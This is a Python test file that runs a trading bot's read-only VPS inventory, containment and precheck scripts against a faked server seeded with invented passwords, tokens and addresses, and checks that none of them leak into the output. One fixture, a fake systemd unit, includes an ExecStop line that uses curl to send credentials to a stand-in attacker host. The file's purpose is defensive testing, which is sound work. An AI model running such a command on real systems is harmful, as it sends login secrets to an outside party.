"""test_m21_readonly_bundle_output.py: what the read-only VPS bundle can print.

Runs the real docs/runbooks/paper/paper_p0_readonly.sh against a fake VPS (temporary directory, fake systemctl, ss,
journalctl and pgrep) with invented secrets planted in every input it reads, and the changed parts of a2_containment.sh
and a2_precheck.sh. Offline: it shows how the scripts behave for given inputs, not what the real VPS holds.

Review finding (Issue #3, 29 Dec 2026): masking a log line by pattern left the second word of a quoted password visible.
The scripts now print recognised values only, so an unexpected input cannot reach the output.
"""
from __future__ import annotations

import json
import os
import re
import sqlite3
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path

import _test_isolation  # noqa: E402
_test_isolation.install()

RUNBOOKS = Path(__file__).resolve().parent / "docs" / "runbooks"
P0 = (RUNBOOKS / "paper" / "paper_p0_readonly.sh").read_text()
PRECHECK = (RUNBOOKS / "a2" / "a2_precheck.sh").read_text()
CONTAINMENT = (RUNBOOKS / "a2" / "a2_containment.sh").read_text()

# Every fragment must be absent from all output. Quoted, spaced, split, unusual and id-like values.
SECRETS = ["sample", "secondword", "DU1234567", "U7654321", "DU***", "hunter2", "correct horse", "battery", "myibuser", "tok_9f8e7d",
           "ghp_ABCDEF", "203.0.113.9", "2001:db8::7", "vps-secret-host", "Zq9!x", "s3cr3t", "Passw0rd", "p@ss/word", "api.evil.example"]
REVIEW_LINE = 'ERROR Login password="sample secondword" API account=DU1234567'
HOSTILE = [
    REVIEW_LINE,
    "2026-07-05 23:45:01:123 IBC: Login attempt: myibuser password='correct horse battery' account U7654321",
    '2026-07-05 23:45:02:000 ERROR {"password": "hunter2 s3cr3t", "token":"tok_9f8e7d"}',
    "2026-07-05 23:45:03:000 API session Authorization: Bearer tok_9f8e7d from 203.0.113.9 and 2001:db8::7",
    "2026-07-05 23:45:04:000 java.lang.IllegalStateException: Zq9!x Passw0rd\\nhunter2",
    "2026-07-05 23:45:05:000 com.hunter2.s3cr3tException restart https://myibuser:p@ss/word@api.evil.example/",
    "hunter2 2026-07-05 23:45:06 Shutdown Passw0rd",
    "2026-07-05 23:45:07hunter2 login \u2028 pass\u200bword = Zq9!x \x1b[31mhunter2",
    "Exception " + "s3cr3t " * 3000,
    "password hunter2 (no event word)",
]
START = """#!/bin/bash
export TWS_MAJOR_VRSN=1030
TRADING_MODE=paper
TWOFA_TIMEOUT_ACTION="hunter2 s3cr3t"
IBC_INI=@IBC@/config.paper.ini
IBC_PATH=/opt/ibc
TWS_PATH="${HOME}/Jts"
TWS_SETTINGS_PATH=/srv/myibuser/hunter2
LOG_PATH="/home/myibuser/correct horse"
TWSPASSWORD="hunter2 s3cr3t"
"""
INI = """IbLoginId=myibuser
IbPassword=correct horse battery
FIXPassword=
SecondFactorDevice=Passw0rd phone
TradingMode=paper
ReadOnlyApi=no
AcceptIncomingConnectionAction=hunter2 s3cr3t
OverrideTwsApiPort=4002
AutoRestartTime=11:45 PM
ClosedownAt=Friday 22:00
CommandServerPort=hunter2
BindAddress=203.0.113.9
ControlFrom=127.0.0.1, vps-secret-host
TrustedTwsApiClientIPs=2001:db8::7
"""
ENV = """BROKER=paper
IBKR_HOST=127.0.0.1
IBKR_PORT=4002
IBKR_ACCOUNT=DU1234567
IBKR_LIVE_CONFIRMED="hunter2 s3cr3t"
ALPACA_SECRET="correct horse battery"
"""
SYSTEMCTL = r"""#!/bin/bash
case "$*" in
  *"--value ibgateway.service"*) echo "{ path=@IBC@/start_ibgateway.sh ; argv[]=@IBC@/start_ibgateway.sh --pw=hunter2 ; }" ;;
  show*) printf '%s\n' UnitFileState=enabled ActiveState=active SubState=running Result=success ExecMainStatus=0 NRestarts=3 \
      "ActiveEnterTimestamp=Tue 2026-12-29 08:00:00 UTC" "InactiveEnterTimestamp=hunter2 s3cr3t" \
      FragmentPath=/etc/systemd/system/ibgateway.service DropInPaths=/etc/systemd/system/ibgateway.service.d/hunter2.conf ;;
  cat*) printf '%s\n' '[Service]' 'ExecStart=/opt/ibc/start_ibgateway.sh --user=myibuser --pw="correct horse battery"' \
      'ExecStop=/bin/sh -c "curl -u myibuser:hunter2 https://api.evil.example"' Restart=always RestartSec=30s User=root \
      'TimeoutStopSec=hunter2' 'Environment=PW=hunter2' ;;
esac
"""


class Vps:
    def __init__(self, tc):
        d = tempfile.TemporaryDirectory()
        tc.addCleanup(d.cleanup)
        self.root = Path(d.name).resolve()
        self.app, self.ibc, self.bin = self.root / "app", self.root / "ibc", self.root / "bin"
        self.log = self.root / "ibgateway.log"
        self.write(self.ibc / "start_ibgateway.sh", START.replace("@IBC@", str(self.ibc)))
        self.write(self.ibc / "config.paper.ini", INI)
        self.write(self.ibc / "myibuser-hunter2.ini", "TradingMode=paper\n")
        self.write(self.app / ".env", ENV)
        self.write(self.log, "\n".join(HOSTILE) + "\n2026-07-05 23:46:00:000 IBC: Login has completed\n")
        self.write(self.app / "bot/__init__.py", "print('hunter2 on import')\n")
        self.write(self.app / "bot/paper_loop_d2/__init__.py", "")
        self.write(self.app / "bot/paper_loop_d2/ibkr_adapter.py", "EXPECTED_PAPER_ACCOUNT = 'DU1234567'\n")
        self.health(status="service_active_api_port_open", ready_for_ibkr_trading=True, mode="paper", expected_port=4002,
                    login_error_detected=False, evidence="hunter2 s3cr3t")
        self.write(self.app / "bot/universe/__init__.py", "")
        self.write(self.app / "bot/universe/active_selection.py", "def get_scan_ready_symbols():\n    return ['AAPL', 'BRK.B', 'MSFT']\n")
        (self.app / "venv/bin").mkdir(parents=True)
        os.symlink(sys.executable, self.app / "venv/bin/python3")
        self.db()
        self.cmd("systemctl", SYSTEMCTL.replace("@IBC@", str(self.ibc)))
        self.cmd("id", "#!/bin/bash\necho 0\n")
        self.cmd("ss", "#!/bin/bash\n" + '''echo 'LISTEN 0 50 127.0.0.1:4002 0.0.0.0:* users:(("java",pid=7,fd=3))'\n''')
        self.cmd("pgrep", "#!/bin/bash\n" + '''[ "$2" = Xvfb ] && echo '9 Xvfb :99 -auth /home/myibuser/hunter2' ||
echo '7 java -cp IBC.jar ibcalpha.ibc.IbcGateway myibuser "correct horse battery"'\n''')
        self.cmd("journalctl", "#!/bin/bash\n" + '''cat <<'X'
2026-09-03T06:46:27+0000 vps-secret-host systemd[1]: Stopping ibgateway.service - hunter2 s3cr3t...
2026-09-03T06:46:28+0000 vps-secret-host systemd[1]: ibgateway.service: Main process exited, code=exited, status=1/FAILURE
2026-09-03T06:46:29+0000 vps-secret-host start_ibgateway.sh[8]: Failed login myibuser password="correct horse"
X\n''')

    @staticmethod
    def write(p, t):
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(t)

    def cmd(self, name, body):
        self.write(self.bin / name, body)
        (self.bin / name).chmod(0o755)

    def health(self, **h):
        self.write(self.app / "bot/gateway_health.py", "def assemble_health():\n    print('hunter2')\n    return %r\n" % (h,))

    def db(self, policy=None, scope="ibkr_paper", source="unavailable"):
        p = self.app / "data/signals.db"
        p.parent.mkdir(exist_ok=True)
        p.unlink(missing_ok=True)
        c = sqlite3.connect(p)
        c.executescript("""CREATE TABLE portfolio_risk_state(key, value); CREATE TABLE risk_decisions(broker_scope, result, taken_at);
            CREATE TABLE auto_trading_authorizations(created_at_utc);
            CREATE TABLE daily_state_per_broker(broker_scope, date, daily_pnl_source, daily_pnl_available, fresh_reads_count,
                                                last_ingested_at, lifecycle_json);""")
        c.execute("INSERT INTO portfolio_risk_state VALUES('broker_allocation_policy', ?)", (json.dumps(policy or {
            "global": {"auto_trading_enabled": False, "kill_switch": True, "max_daily_loss": 50.5, "auto_trading_enabled_until_utc": None},
            "routing": {"allowed_brokers": ["paper", "ibkr_paper"]}}),))
        c.execute("INSERT INTO daily_state_per_broker VALUES(?, '2026-07-06', ?, 0, 0, '2026-07-06T20:00:00+00:00', ?)",
                  (scope, source, json.dumps({"exposure_status": "exposure_unknown"})))
        c.execute("INSERT INTO risk_decisions VALUES('ibkr_paper', 'block', '2026-07-01')")
        c.commit()
        c.close()

    def run(self):
        s = P0
        for a, b in (("APP=/opt/algo-trader\n", "APP=%s\n" % self.app), ("IBC=/opt/ibc\n", "IBC=%s\n" % self.ibc),
                     ("GL=/var/log/ibgateway/ibgateway.log\n", "GL=%s\n" % self.log)):
            assert s.count(a) == 1, a
            s = s.replace(a, b)
        f = self.root / "p0.sh"
        f.write_text(s)
        r = subprocess.run(["bash", str(f)], capture_output=True, text=True, timeout=120, stdin=subprocess.DEVNULL,
                           env={"PATH": "%s:/usr/bin:/bin" % self.bin, "HOME": "/root"})
        return r.returncode, r.stdout, r.stderr


class _Base(unittest.TestCase):
    def setUp(self):
        self.v = Vps(self)

    def go(self, rc, *needles, absent=()):
        got, out, err = self.v.run()
        self.assertEqual(got, rc, out + err)
        self.assertEqual(err, "")
        for s in SECRETS:
            self.assertNotIn(s, out)
        self.assertNotIn(str(self.v.root), out)
        for n in needles:
            self.assertIn(n, out)
        for n in absent:
            self.assertNotIn(n, out)
        return out


class P0Output(_Base):
    def test_hostile_inputs_print_no_secret_and_keep_the_diagnosis(self):
        self.go(0, "P0 INVENTORY COMPLETE",
                "ActiveState=active", "NRestarts=3", "ActiveEnterTimestamp=Tue 2026-12-29 08:00:00 UTC", "InactiveEnterTimestamp=<other>",
                "DropInPaths: 1", "ExecStart: program /opt/ibc/start_ibgateway.sh, 4 argument(s), not shown", "Restart=always",
                "RestartSec=30s", "TimeoutStopSec=<other>", "Xvfb processes: 1, display(s): :99", "gateway/IBC java processes: 1",
                "TWS_MAJOR_VRSN=1030", "TRADING_MODE=paper", "TWOFA_TIMEOUT_ACTION=<other>", "TWS_PATH=${HOME}/Jts",
                "TWS_SETTINGS_PATH=/<dir>/<dir>/<file>", "/opt/ibc/config.paper.ini (mode=", "[used by the start script]", "/opt/ibc/<file> (mode=",
                "TradingMode=paper", "AcceptIncomingConnectionAction=<other>", "OverrideTwsApiPort=4002", "AutoRestartTime=11:45 PM",
                "ClosedownAt=Friday 22:00", "BindAddress: <other address> x1", "ControlFrom: loopback x1, <other address> x1",
                "IbLoginId=<set>", "IbPassword=<set>", "FIXPassword=<empty>", "SecondFactorDevice=<set>",
                "main process exited (exited, status 1)", "2026-09-03T06:46:27+0000",
                "listener port 4002 on loopback, process: java", "BROKER=paper IBKR_HOST=loopback IBKR_PORT=4002 IBKR_LIVE_PORT=<absent>",
                "IBKR_LIVE_CONFIRMED=<other>", "matches the expected paper account of the loop: yes",
                "policy global     auto=False kill=True until=None caps(capital,single,daily_loss,positions)=(None, None, 50.5, None)",
                "allowed_brokers=[paper, ibkr_paper]", "ibkr_paper  date=2026-07-06 pnl_source=unavailable pnl_available=0",
                "exposure_status=exposure_unknown", "ibkr_paper block x1", "status=service_active_api_port_open ready_for_ibkr_trading=True mode=paper",
                "scan-ready symbols: 3")

    def test_log_events(self):
        out = self.go(0, "count login completed            1", "count exception or error         5", "count closing or shutdown        1",
                      "2026-07-05 23:46:00  login completed", "2026-07-05 23:45:04  exception or error (IllegalStateException)",
                      "2026-07-05 23:45:02  exception or error (type not recognised)", "no timestamp         shutdown")
        self.assertIn("last 10 recognised events", out)

    def test_review_example_alone(self):
        self.v.write(self.v.log, REVIEW_LINE + "\n")
        self.go(0, "count exception or error         1", "no timestamp         exception or error (type not recognised)",
                absent=("password", "account="))

    def test_log_line_of_any_shape(self):
        """Each hostile text next to each event word: only the event name may appear."""
        words = ("Login", "login", "API", "listening", "Unrecognized Username or Password", "Second Factor", "session", "Shutdown", "restart",
                 "Exception", "ERROR", "Login has completed", "API server listening", "Existing session detected", "Closing")
        for i in range(0, len(words), 5):
            self.v.write(self.v.log, "".join("%s %s=%s%s%s\n" % (w, k, q, s, q) for w in words[i:i + 5] for q in ("", '"', "'", "`")
                                             for k in ("password", "pin", "x") for s in SECRETS))
            self.go(0)

    def test_last_25_events_in_order(self):
        self.v.write(self.v.log, "".join("2026-07-05 10:%02d:00:000 IBC: Login has completed\n" % i for i in range(40)))
        out = self.go(0, "last 25 recognised events", "count login completed            40", "2026-07-05 10:39:00")
        self.assertNotIn("10:14:00", out)

    def test_hostile_database(self):
        self.v.db(policy={"global": {"auto_trading_enabled": "hunter2", "kill_switch": ["s3cr3t"], "max_daily_loss": "Passw0rd",
                                     "auto_trading_enabled_until_utc": "2026-01-01 hunter2"}, "routing": {"allowed_brokers": ["hunter2", 7]}},
                  scope="ibkr_paper", source="hunter2 s3cr3t")
        self.go(0, "auto=<other> kill=<other> until=<other>", "allowed_brokers=[<other>, <other>]", "pnl_source=<other>")
        self.v.db(policy={"routing": "hunter2", "global": "s3cr3t"}, scope="hunter2")
        self.go(0, "allowed_brokers=None", "latest day per scope: <other> 2026-07-06", "no row (M14 treats")

    def test_hostile_health_and_journal_tables(self):
        self.v.health(status="hunter2", ready_for_ibkr_trading="s3cr3t", mode="Passw0rd", expected_port="hunter2", login_error_detected="x")
        c = sqlite3.connect(self.v.app / "data/paper_lifecycles.db")
        c.executescript("CREATE TABLE loop_cycles(a); CREATE TABLE hunter2(a);")
        c.close()
        self.go(0, "status=<other> ready_for_ibkr_trading=<other> mode=<other> expected_port=<other>",
                "paper_lifecycles.db tables: loop_cycles; other tables: 1")


class P0Attention(_Base):
    """The diagnosis and the exit codes of the earlier version are kept."""

    def test_live_settings(self):
        self.v.write(self.v.ibc / "start_ibgateway.sh", START.replace("@IBC@", str(self.v.ibc)).replace("MODE=paper", 'MODE="live"'))
        self.v.write(self.v.ibc / "config.paper.ini", INI.replace("TradingMode=paper", "TradingMode=live"))
        self.v.write(self.v.app / ".env", "BROKER=ibkr_live\nIBKR_ACCOUNT=U7654321\nIBKR_LIVE_CONFIRMED=yes\nIBKR_LIVE_ACCOUNT=U7654321\n")
        self.v.cmd("ss", "#!/bin/bash\necho 'LISTEN 0 50 0.0.0.0:4001 0.0.0.0:*'\n")
        self.v.health(status="service_active_api_port_open", mode="live")
        self.go(3, "sets TRADING_MODE=live", "the IBC config the gateway uses has TradingMode=live", "a LIVE IBKR API port (4001/7496) is listening",
                "BROKER=ibkr_live", "IBKR_LIVE_CONFIRMED=yes", "IBKR_LIVE_ACCOUNT is set", "is not the expected paper account", "reports LIVE mode",
                "P0 INVENTORY: 8 attention item(s)", "listener port 4001 on all interfaces")

    def test_failures_are_attention_and_print_no_data(self):
        cases = {
            ".env broker settings": lambda v: (v.app / ".env").unlink(),
            "signals.db could not be opened": lambda v: v.write(v.app / "data/signals.db", "hunter2 not a database " * 50),
            "broker_allocation_policy is not valid JSON": lambda v: self.sql(v, "UPDATE portfolio_risk_state SET value='{hunter2 s3cr3t'"),
            "required read failed: risk_decisions": lambda v: self.sql(v, "DROP TABLE risk_decisions"),
            "required read failed: portfolio_risk_state": lambda v: self.sql(v, "DROP TABLE portfolio_risk_state"),
            "paper_lifecycles.db: did not complete": lambda v: v.write(v.app / "data/paper_lifecycles.db", "hunter2 " * 200),
            "M15.4 gateway health: did not complete": lambda v: v.write(v.app / "bot/gateway_health.py", "raise RuntimeError('hunter2 s3cr3t')\n"),
            "universe: did not complete": lambda v: v.write(v.app / "bot/universe/active_selection.py", "def get_scan_ready_symbols(): return []\n"),
            "the gateway start script could not be read": lambda v: (v.ibc / "start_ibgateway.sh").unlink(),
            "named by the start script could not be read": lambda v: (v.ibc / "config.paper.ini").unlink(),
            "systemctl gave no state": lambda v: v.cmd("systemctl", "#!/bin/bash\necho 'hunter2 s3cr3t' >&2; exit 1\n"),
            "the listener check failed": lambda v: v.cmd("ss", "#!/bin/bash\necho hunter2 >&2; exit 1\n"),
        }
        for needle, change in cases.items():
            with self.subTest(needle=needle):
                self.v = Vps(self)
                change(self.v)
                self.go(3, needle)

    @staticmethod
    def sql(v, q):
        c = sqlite3.connect(v.app / "data/signals.db")
        c.execute(q)
        c.commit()
        c.close()

    def test_optional_items_absent(self):
        self.sql(self.v, "DROP TABLE auto_trading_authorizations")
        self.sql(self.v, "DELETE FROM portfolio_risk_state")
        self.v.log.unlink()
        self.v.cmd("ss", "#!/bin/bash\n:\n")
        self.go(0, "table absent (no D0 action recorded yet)", "absent (DEFAULT_POLICY", "gateway log: not readable", "no IBKR API listener",
                "paper_lifecycles.db: absent")

    def test_not_root(self):
        self.v.cmd("id", "#!/bin/bash\necho 1000\n")
        self.go(1, "run as root", absent=("== 1.",))

    def test_nothing_is_written(self):
        (self.v.root / "p0.sh").write_text("")

        def snap():
            return sorted((str(p), p.lstat().st_mtime_ns, p.lstat().st_size) for p in self.v.root.rglob("*") if p.name != "p0.sh")
        before = snap()
        self.go(0)
        self.assertEqual(snap(), before)


class P0Source(unittest.TestCase):
    def test_no_raw_text_path_to_the_output(self):
        self.assertNotIn("mask", P0.replace("not a masked copy", ""))
        self.assertNotRegex(P0, r"\|\s*(sed|awk|tail|head|cat|cut|tee)\b")
        self.assertEqual(P0.count("2>&1"), 0)                          # no error text in the output
        self.assertNotIn("%r", P0)
        # repr() only inside the two helpers that first check the value is a number or a flag
        self.assertEqual([l.split("(")[0] for l in P0.splitlines() if "repr(" in l], ["def number", "def flag"])


class ContainmentAndPrecheck(unittest.TestCase):
    def test_containment_names_the_process_but_not_its_arguments(self):
        scan = re.search(r"(?s)^SCAN='(.*?)'\n", CONTAINMENT, re.M).group(1)
        with tempfile.TemporaryDirectory() as t:
            (Path(t) / "main.py").write_text("import time\ntime.sleep(60)\n")
            p = subprocess.Popen([sys.executable, "main.py", "--password=correct horse battery", "--account=DU1234567"], cwd=t)
            try:
                end = time.monotonic() + 10
                while b"main.py" not in Path("/proc/%d/cmdline" % p.pid).read_bytes() and time.monotonic() < end:
                    time.sleep(0.02)
                r = subprocess.run([sys.executable, "-I", "-c", scan], capture_output=True, text=True, timeout=60)
            finally:
                p.kill()
                p.wait()
        self.assertEqual(r.returncode, 3)
        self.assertIn("bot process: pid %d names main.py (command line not shown)" % p.pid, r.stdout)
        for s in SECRETS:
            self.assertNotIn(s, r.stdout + r.stderr)

    def test_containment_kill_switch_value(self):
        code = re.search(r"KS=\$\(python3 -I -c '(.*?)'", CONTAINMENT).group(1)
        with tempfile.TemporaryDirectory() as t:
            f = Path(t) / "k.json"
            for body, want in (('{"active": true}', "True"), ('{"active": "hunter2"}', "False"), ('{"active": "True"}', "False"),
                               ("{}", "False"), ('hunter2 s3cr3t', "")):
                f.write_text(body)
                r = subprocess.run([sys.executable, "-I", "-c", code.replace("/opt/algo-trader/data/kill_switch.json", str(f))],
                                   capture_output=True, text=True)
                self.assertEqual(r.stdout.strip(), want)

    def test_precheck_env_values(self):
        code = re.search(r"(?s)ENVOUT=.*?<<'PY'[^\n]*\n(.*?)\nPY\n", PRECHECK).group(1)
        with tempfile.TemporaryDirectory() as t:
            f = Path(t) / "env"
            f.write_text("BROKER=ibkr_paper\nIBKR_PORT=4002\nRISK_MAX=2.5\nGATEWAY_WATCHDOG_MODE=alert_only\nSIGNALS_DB_PATH=data/signals.db\n"
                         "DASHBOARD_ENV=\"correct horse battery\"\nRISK_NOTE=hunter2 s3cr3t\nIBKR_HOST=203.0.113.9\nALPACA_SECRET=tok_9f8e7d\n")
            r = subprocess.run([sys.executable, "-I", "-c", code, str(f)], capture_output=True, text=True)
        for n in ("BROKER=ibkr_paper", "IBKR_PORT=4002", "RISK_MAX=2.5", "GATEWAY_WATCHDOG_MODE=alert_only", "SIGNALS_DB_PATH=data/signals.db",
                  "DASHBOARD_ENV=<set, not shown>", "RISK_NOTE=<set, not shown>", "IBKR_HOST=<set, not shown>", "ALPACA_SECRET=<set>", "ENV_PARSE_OK"):
            self.assertIn(n, r.stdout)
        for s in SECRETS:
            self.assertNotIn(s, r.stdout + r.stderr)

    def test_precheck_git_lines(self):
        """A clone recorded with a token in its URL: the old line was cut before it was masked."""
        lines = [l for l in PRECHECK.splitlines() if l.startswith(("echo \"head=", "echo \"origin: "))]
        self.assertEqual(len(lines), 2)
        with tempfile.TemporaryDirectory() as t:
            git = Path(t) / "git"
            for url, want in (("https://ghp_ABCDEF@github.com/mikemitakidis/algotrading.git", "the expected GitHub repository"),
                              ("https://github.com/mikemitakidis/algotrading", "the expected GitHub repository"),
                              ("https://api.evil.example/hunter2", "<other>")):
                git.write_text('#!/bin/bash\n[ "$1" = reflog ] && echo "HEAD@{2026-11-07 19:02:11 +0000} clone: from %s" || echo "%s"\n' % (url, url))
                git.chmod(0o755)
                r = subprocess.run(["bash", "-c", "HEAD=015d2cea927b BR=main\n" + "\n".join(lines)], capture_output=True, text=True,
                                   env={"PATH": "%s:/usr/bin:/bin" % t})
                self.assertIn("last_move=HEAD@{2026-11-07 19:02:11 +0000} clone\n", r.stdout)
                self.assertIn("origin: " + want, r.stdout)
                for s in SECRETS + ["github.com"]:
                    self.assertNotIn(s, r.stdout + r.stderr)


if __name__ == "__main__":
    unittest.main()
